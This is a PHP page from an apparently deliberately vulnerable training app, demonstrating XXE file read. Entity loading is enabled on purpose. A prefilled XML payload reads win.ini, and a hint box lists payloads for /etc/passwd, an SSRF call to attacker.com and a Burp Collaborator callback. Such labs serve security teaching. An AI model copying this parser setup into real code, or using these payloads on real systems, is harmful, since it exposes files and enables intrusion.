<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'XXE File Read';
include '../includes/header.php';
$output=''; $error='';
if($_SERVER['REQUEST_METHOD']==='POST'){
    $xml_data=$_POST['xml']??'';
    libxml_disable_entity_loader(false); // VULNERABLE - entities enabled
    $doc=@simplexml_load_string($xml_data,null,LIBXML_NOENT|LIBXML_DTDLOAD);
    if($doc!==false){
        $output=print_r($doc,true);
    } else {
        $errors=libxml_get_errors();
        $output=implode("\n",array_map(fn($e)=>$e->message,$errors));
    }
    siem_log($conn,'CRITICAL','XXE_READ',"XXE file read attempt",$xml_data);
}
?>
<div class="container">
<div class="page-title">📄 XXE — XML External Entity File Read</div>
<div class="page-desc">ID: xxe-01 | CRITICAL — XML parser with external entities enabled</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">📋 XML User Data Parser</div>
  <form method="POST">
    <div class="form-group"><label>XML Input</label>
    <textarea name="xml" rows="10" style="font-family:monospace;font-size:12px;"><?php echo htmlspecialchars($_POST['xml']??'<?xml version="1.0"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<user>
  <name>&xxe;</name>
</user>'); ?></textarea></div>
    <button type="submit" class="btn btn-danger">📤 Parse XML</button>
  </form>
</div>
<div class="card">
  <div class="card-title">📊 Parsed Output</div>
  <?php if($output): ?><div class="terminal"><?php echo htmlspecialchars($output); ?></div><?php endif; ?>
  <div class="hint-box hint-danger" style="margin-top:10px;"><div class="hint-title">⚡ XXE Payloads</div>
  Windows: <code>file:///c:/windows/win.ini</code><br>
  Linux: <code>file:///etc/passwd</code><br>
  SSRF: <code>SYSTEM "http://attacker.com/x"</code><br>
  Burp: <code>SYSTEM "http://YOUR.burpcollaborator.net"</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
